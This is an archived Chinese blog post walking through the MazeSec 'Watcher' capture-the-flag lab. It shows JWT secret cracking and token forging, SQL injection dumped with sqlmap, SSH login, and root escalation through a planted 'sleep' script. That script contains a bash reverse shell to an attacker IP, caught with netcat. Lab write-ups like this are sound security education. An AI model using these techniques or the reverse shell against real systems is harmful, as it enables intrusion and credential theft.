---
title: Watcher[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Watcher
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 07-blueteam-defense
tags: []
summary: Aristore 的个人博客，记录 CTF、渗透测试、数字取证、应急响应与独立开发中的学习、实践和思考。
license: 版权归原作者所有
content_hash: sha256:5e36cddec64f7057d6ae9082d45c94ca49b91d34882866dfcc2ddb635d0b84f1
---

> **原文标题**：Watcher[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Watcher>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# IP=192.168.5.143
3
```

扫描端口

bash

```bash
1┌──(root㉿kali)-[~]
2└─# rustscan -a $IP --ulimit 5000 -- -sV -sC
3.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
4| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
5| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
6`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
7The Modern Day Port Scanner.
8________________________________________
9: http://discord.skerritt.blog         :
10: https://github.com/RustScan/RustScan :
11 --------------------------------------
12😵 https://admin.tryhackme.com
13
14[~] The config file is expected to be at "/root/.rustscan.toml"
15[~] Automatically increasing ulimit value to 5000.
16Open 192.168.5.143:22
17Open 192.168.5.143:5000
18[~] Starting Script(s)
19[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sV -sC" on ip 192.168.5.143
20Depending on the complexity of the script, results may take some time to appear.
21[~] Starting Nmap 7.95 ( https://nmap.org ) at 2026-06-01 08:35 EDT
22NSE: Loaded 157 scripts for scanning.
23NSE: Script Pre-scanning.
24NSE: Starting runlevel 1 (of 3) scan.
25Initiating NSE at 08:35
26Completed NSE at 08:35, 0.00s elapsed
27NSE: Starting runlevel 2 (of 3) scan.
28Initiating NSE at 08:35
29Completed NSE at 08:35, 0.00s elapsed
30NSE: Starting runlevel 3 (of 3) scan.
31Initiating NSE at 08:35
32Completed NSE at 08:35, 0.00s elapsed
33Initiating ARP Ping Scan at 08:35
34Scanning 192.168.5.143 [1 port]
35Completed ARP Ping Scan at 08:35, 0.05s elapsed (1 total hosts)
36Initiating Parallel DNS resolution of 1 host. at 08:35
37Completed Parallel DNS resolution of 1 host. at 08:35, 0.00s elapsed
38DNS resolution of 1 IPs took 0.01s. Mode: Async [#: 2, OK: 1, NX: 0, DR: 0, SF: 0, TR: 1, CN: 0]
39Initiating SYN Stealth Scan at 08:35
40Scanning Watcher.lan (192.168.5.143) [2 ports]
41Discovered open port 22/tcp on 192.168.5.143
42Discovered open port 5000/tcp on 192.168.5.143
43Completed SYN Stealth Scan at 08:35, 0.04s elapsed (2 total ports)
44Initiating Service scan at 08:35
45Scanning 2 services on Watcher.lan (192.168.5.143)
46Completed Service scan at 08:35, 6.09s elapsed (2 services on 1 host)
47NSE: Script scanning 192.168.5.143.
48NSE: Starting runlevel 1 (of 3) scan.
49Initiating NSE at 08:35
50Completed NSE at 08:35, 0.58s elapsed
51NSE: Starting runlevel 2 (of 3) scan.
52Initiating NSE at 08:35
53Completed NSE at 08:35, 0.01s elapsed
54NSE: Starting runlevel 3 (of 3) scan.
55Initiating NSE at 08:35
56Completed NSE at 08:35, 0.00s elapsed
57Nmap scan report for Watcher.lan (192.168.5.143)
58Host is up, received arp-response (0.00098s latency).
59Scanned at 2026-06-01 08:35:41 EDT for 6s
60
61PORT     STATE SERVICE REASON         VERSION
6222/tcp   open  ssh     syn-ack ttl 64 OpenSSH 10.0p2 Debian 7+deb13u1 (protocol 2.0)
635000/tcp open  http    syn-ack ttl 64 Gunicorn
64| http-title: Maze_Sec - Login
65|_Requested resource was /login
66|_http-server-header: gunicorn
67| http-methods:
68|_  Supported Methods: GET OPTIONS HEAD
69MAC Address: 08:00:27:1E:D2:D8 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
70Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
71
72NSE: Script Post-scanning.
73NSE: Starting runlevel 1 (of 3) scan.
74Initiating NSE at 08:35
75Completed NSE at 08:35, 0.00s elapsed
76NSE: Starting runlevel 2 (of 3) scan.
77Initiating NSE at 08:35
78Completed NSE at 08:35, 0.00s elapsed
79NSE: Starting runlevel 3 (of 3) scan.
80Initiating NSE at 08:35
81Completed NSE at 08:35, 0.00s elapsed
82Read data files from: /usr/share/nmap
83Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
84Nmap done: 1 IP address (1 host up) scanned in 7.20 seconds
85           Raw packets sent: 3 (116B) | Rcvd: 3 (116B)
```

# user shell

登录后获得 Cookie 中的 JWT Token，解码Payload：

json

```json
1{
2  "username": "testuser456",
3  "level": "normal",
4  "iat": 1780317717,
5  "exp": 1780321317
6}
```

用 `john` 爆破 JWT 密钥：

bash

```bash
1(base) ┌──(kali㉿kali)-[~/Desktop]
2└─$ echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3R1c2VyNDU2IiwibGV2ZWwiOiJub3JtYWwiLCJpYXQiOjE3ODAzMTc3MTcsImV4cCI6MTc4MDMyMTMxN30.jqL4m8kVi-cAmqZZvlRhvzXmoARbkKqwad4avdnBINs" > jwt.txt
3
4(base) ┌──(kali㉿kali)-[~/Desktop]
5└─$ john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256
6Using default input encoding: UTF-8
7Loaded 1 password hash (HMAC-SHA256 [password is key, SHA256 128/128 AVX 4x])
8Will run 4 OpenMP threads
9Press 'q' or Ctrl-C to abort, almost any other key for status
10maze             (?)
111g 0:00:00:01 DONE (2026-06-01 09:15) 0.8771g/s 4997Kp/s 4997Kc/s 4997KC/s mazney..mayor1962
12Use the "--show" option to display all of the cracked passwords reliably
13Session completed.
```

得到密钥 `maze`

到 [JSON Web Tokens - jwt.io](https://www.jwt.io/) 伪造 Token 即可访问 `/admin` 管理面板

管理员面板通过 `/api/settings/update` 接口发送 JSON 来更新设置：

javascript

```javascript
1fetch('/api/settings/update', {
2    method: 'POST',
3    headers: { 'Content-Type': 'application/json' },
4    body: JSON.stringify({ key: key, value: value })
5})
```

正常请求响应：

text

```
1{"code":200,"current_value":"dark","msg":"设置已更新"}
```

这个API接受任意 `key` 和 `value`，没有任何过滤。尝试在 `value` 中注入特殊字符来探测是否存在SQL注入：

bash

```bash
1┌──(root㉿kali)-[~]
2└─# curl -X POST http://192.168.5.143:5000/api/settings/update \
3  -H "Content-Type: application/json" \
4  -H "Cookie: token=<admin_jwt>" \
5  -d '{"key":"log_level","value":"\n__import__('\''os'\'')\n"}'
6{"code":500,"msg":"\u6570\u636e\u5e93\u9519\u8bef: near \"os\": syntax error"}
```

这个错误暴露的信息：

1. 后端使用 SQLite 数据库：`near "os": syntax error` 是SQLite特有的报错格式
2. value 参数存在SQL注入：单引号 `'` 破坏了SQL语句的字符串边界，导致SQL语法错误
3. 是一个带报错回显的注入点

使用 sqlmap 确认注入点

bash

```bash
1┌──(root㉿kali)-[~]
2└─# sqlmap -u "http://192.168.5.143:5000/api/settings/update" \
3  --data='{"key":"log_level","value":"*"}' \
4  --cookie="token=<admin_jwt>" \
5  --dbms=sqlite \
6  --level=2 --risk=2 \
7  --technique=B \
8  --batch
9
10...
11[09:25:57] [CRITICAL] connection timed out to the target URL. sqlmap is going to retry the request(s)
12(custom) POST parameter 'JSON #1*' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
13sqlmap identified the following injection point(s) with a total of 89 HTTP(s) requests:
14---
15Parameter: JSON #1* ((custom) POST)
16    Type: boolean-based blind
17    Title: SQLite AND boolean-based blind - WHERE, HAVING, GROUP BY or HAVING clause (JSON)
18    Payload: {"key":"log_level","value":"' AND CASE WHEN 8390=8390 THEN 8390 ELSE JSON(CHAR(106,114,66,79)) END AND 'wjeu'='wjeu"}
19---
20[09:25:57] [INFO] the back-end DBMS is SQLite
21back-end DBMS: SQLite
22[09:25:57] [WARNING] HTTP error codes detected during run:
23500 (Internal Server Error) - 28 times
24[09:25:57] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/192.168.5.143'
25[09:25:57] [WARNING] your sqlmap version is outdated
26
27[*] ending @ 09:25:57 /2026-06-01/
```

可以布尔盲注，先枚举数据库表：

bash

```bash
1┌──(root㉿kali)-[~]
2└─# sqlmap -u "http://192.168.5.143:5000/api/settings/update" \
3  --data='{"key":"log_level","value":"*"}' \
4  --cookie="token=<admin_jwt>" \
5  --dbms=sqlite \
6  --technique=B \
7  --batch \
8  --tables
9
10...
11<current>
12[4 tables]
13+-----------------+
14| secret          |
15| settings        |
16| sqlite_sequence |
17| users           |
18+-----------------+
19
20[09:32:57] [WARNING] HTTP error codes detected during run:
21500 (Internal Server Error) - 127 times
22[09:32:57] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/192.168.5.143'
23[09:32:57] [WARNING] your sqlmap version is outdated
24
25[*] ending @ 09:32:57 /2026-06-01/
```

结果共4个表，全部导出来：

bash

```bash
1┌──(root㉿kali)-[~]
2└─# sqlmap -u "http://192.168.5.143:5000/api/settings/update" \
3  --data='{"key":"log_level","value":"*"}' \
4  --cookie="token=<admin_jwt>" \
5  --dbms=sqlite \
6  --technique=B \
7  --batch \
8  --threads=5 \
9  --dump-all
10
11...
12[09:38:54] [INFO] retrieved: watcher:mazesec123q1231w!@#!@@#_ 31/32 (96%)
13[09:39:24] [CRITICAL] connection timed out to the target URL. sqlmap is going to retry the request(s)
14[09:39:24] [INFO] retrieved: watcher:mazesec123q1231w!@#!@@#$
15Database: <current>
16Table: secret
17[1 entry]
18+----+----------------------------------+
19| id | secret                           |
20+----+----------------------------------+
21| 1  | watcher:mazesec123q1231w!@#!@@#$ |
22+----+----------------------------------+
23
24[09:39:24] [INFO] table 'SQLite_masterdb.secret' dumped to CSV file '/root/.local/share/sqlmap/output/192.168.5.143/dump/SQLite_masterdb/secret.csv'
25...
```

拿到用户名和密码 `watcher:mazesec123q1231w!@#!@@#$`，直接 ssh 登录

bash

```bash
1┌──(root㉿kali)-[~]
2└─# ssh watcher@$IP
3The authenticity of host '192.168.5.143 (192.168.5.143)' can't be established.
4ED25519 key fingerprint is SHA256:MjoUe5ON03T2UcSPmlU3evmpGUywqf/3IUm0+1p77cI.
5This host key is known by the following other names/addresses:
6    ~/.ssh/known_hosts:5: [hashed name]
7Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
8Warning: Permanently added '192.168.5.143' (ED25519) to the list of known hosts.
9watcher@192.168.5.143's password:
10Linux Watcher 7.0.8-1-liquorix-amd64 #1 ZEN SMP PREEMPT liquorix 7.0-8.1~trixie (2026-05-15) x86_64
11
12The programs included with the Debian GNU/Linux system are free software;
13the exact distribution terms for each program are described in the
14individual files in /usr/share/doc/*/copyright.
15
16Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
17permitted by applicable law.
18Last login: Mon Jun  1 09:41:52 2026 from 192.168.5.153
19watcher@Watcher:~$ id
20uid=1000(watcher) gid=1000(watcher) groups=1000(watcher),100(users)
21watcher@Watcher:~$ ls -la
22total 36
23drwx------ 3 watcher watcher 4096 Jun  1 09:22 .
24drwxr-xr-x 3 root    root    4096 May 22 12:04 ..
25-rw------- 1 watcher watcher  872 Jun  1 09:40 .bash_history
26-rw-r--r-- 1 watcher watcher  220 May 22 12:04 .bash_logout
27-rw-r--r-- 1 watcher watcher 3526 May 22 12:04 .bashrc
28-rw------- 1 watcher watcher   20 Jun  1 09:22 .lesshst
29-rw-r--r-- 1 watcher watcher  807 May 22 12:04 .profile
30drwx-wx-wx 2 watcher watcher 4096 Jun  1 09:41 uploads
31-rw------- 1 watcher watcher   44 May 22 12:56 user.txt
32watcher@Watcher:~$ cat user.txt
33flag{user-c3949567202847f1ad8664095f0a94e4}
```

# root shell

查看运行中的服务

bash

```bash
1watcher@Watcher:~$ systemctl list-units --type=service --state=running
2  UNIT                      LOAD   ACTIVE SUB     DESCRIPTION
3  autoarchive.service       loaded active running AutoArchive root watcher
4  cron.service              loaded active running Regular background program processing daemon
5  dbus.service              loaded active running D-Bus System Message Bus
6  getty@tty1.service        loaded active running Getty on tty1
7  ssh.service               loaded active running OpenBSD Secure Shell server
8  systemd-journald.service  loaded active running Journal Service
9  systemd-logind.service    loaded active running User Login Management
10  systemd-timesyncd.service loaded active running Network Time Synchronization
11  systemd-udevd.service     loaded active running Rule-based Manager for Device Events and Files
12  user@1000.service         loaded active running User Manager for UID 1000
13  watcher.service           loaded active running Watcher CTF Web Service
14
15Legend: LOAD   → Reflects whether the unit definition was properly loaded.
16        ACTIVE → The high-level unit activation state, i.e. generalization of SUB.
17        SUB    → The low-level unit activation state, values depend on unit type.
18
1911 loaded units listed.
```

发现两个自定义服务 `autoarchive.service` 和 `watcher.service`

然后分析 `autoarchive.service`

bash

```bash
1watcher@Watcher:~$ systemctl cat autoarchive.service
2# /etc/systemd/system/autoarchive.service
3[Unit]
4Description=AutoArchive root watcher
5After=network.target
6
7[Service]
8Type=simple
9ExecStart=/usr/bin/env AUTOARCHIVE_HELPER=/opt/autoarchive/archive-helper /opt/autoarchive/sync.sh
10Restart=always
11RestartSec=2
12User=root
13WorkingDirectory=/opt/autoarchive
14
15[Install]
16WantedBy=multi-user.target
```

发现 `autoarchive.service` 以 root 身份运行，执行 `/opt/autoarchive/sync.sh`

且 `/opt/autoarchive/` 无法直接访问：

bash

```bash
1watcher@Watcher:~$ ls -la /opt/autoarchive/
2ls: cannot open directory '/opt/autoarchive/': Permission denied
3watcher@Watcher:~$ cat /opt/autoarchive/sync.sh
4cat: /opt/autoarchive/sync.sh: Permission denied
```

然后分析 autoarchive 进程的行为，先找到 autoarchive 的所有进程 PID

bash

```bash
1watcher@Watcher:~$ cat /sys/fs/cgroup/system.slice/autoarchive.service/cgroup.procs
2368
3394
4395
```

然后挨个看它们在执行什么：

bash

```bash
1watcher@Watcher:~$ cat /proc/368/cmdline | tr '\0' ' '
2/bin/bash /opt/autoarchive/sync.sh
3watcher@Watcher:~$ cat /proc/394/cmdline | tr '\0' ' '
4inotifywait -m -e create /home/watcher/uploads
5watcher@Watcher:~$ cat /proc/395/cmdline | tr '\0' ' '
6/bin/bash /opt/autoarchive/sync.sh
```

关键在 PID 394：`inotifywait` 是 Linux 的文件监控工具，`-m` 是持续监控，`-e create` 是监听文件创建事件，目标是 `/home/watcher/uploads/`，这意味着每当 `uploads` 目录新增一个文件，`sync.sh` 就会收到通知并做某些处理

又注意到 `uploads` 目录 wacher 用户可以写入，既然能写文件进去，sync.sh 收到通知后又会处理它，那 sync.sh 怎么处理就成了关键

接下来观察每次创建文件会发生什么，记录创建文件前的 `cgroup.procs`，创建文件后立刻再看一次，对比多了什么 PID

bash

```bash
1# 获取当前PIDs
2OLD_PID=$(cat /sys/fs/cgroup/system.slice/autoarchive.service/cgroup.procs | sort)
3# 创建一个文件
4touch ./uploads/a.txt
5# 获取新PID
6NEW_PID=$(comm -13 <(echo "$OLD_PID") <(cat /sys/fs/cgroup/system.slice/autoarchive.service/cgroup.procs | sort))
7echo "New PID: $NEW_PID"
8# 查看新进程
9cat /proc/$NEW_PID/cmdline | tr '\0' ' '
10# 确认新进程的父子关系
11cat /proc/$NEW_PID/status | grep PPid
```

输出：

text

```
1New PID: 7248
2sleep 3
3PPid:   395
```

发现新进程是 7248，内容是 `sleep 3`，父进程是 395

也就是说每次在 `uploads` 创建文件，PID 395 的子bash 就会执行一次 `sleep 3`，这个 `sleep 3` 属于 `autoarchive cgroup`，以 root 身份运行

观察到 `/proc/7248/cmdline` 的输出是 `sleep 3` 而非 `/usr/bin/sleep 3`，也就是说 `sync.sh` 使用相对路径执行 `sleep` 命令，并且会 `cd` 到 uploads 目录，因此只要在 `uploads` 目录放置一个名为 `sleep` 的文件就会被以 root 身份执行

接下来创建一个恶意的 sleep 文件反弹 shell

bash

```bash
1python3 -c "
2with open('/home/watcher/uploads/sleep', 'w') as f:
3    f.write('#!/bin/bash\nbash -i >& /dev/tcp/192.168.5.153/4444 0>&1\n')
4"
5chmod +x ./uploads/sleep
6touch ./uploads/trigger.txt
```

bash

```bash
1┌──(kali㉿kali)-[~/Desktop]
2└─$ nc -lvnp 4444
3listening on [any] 4444 ...
4connect to [192.168.5.153] from (UNKNOWN) [192.168.5.143] 45564
5bash: cannot set terminal process group (368): Inappropriate ioctl for device
6bash: no job control in this shell
7root@Watcher:/home/watcher/uploads# id
8uid=0(root) gid=0(root) groups=0(root)
9root@Watcher:/home/watcher/uploads# cd
10root@Watcher:~# cat root.txt
11flag{root-6661e4dc99e9408984d16d30b0c0730c}
```
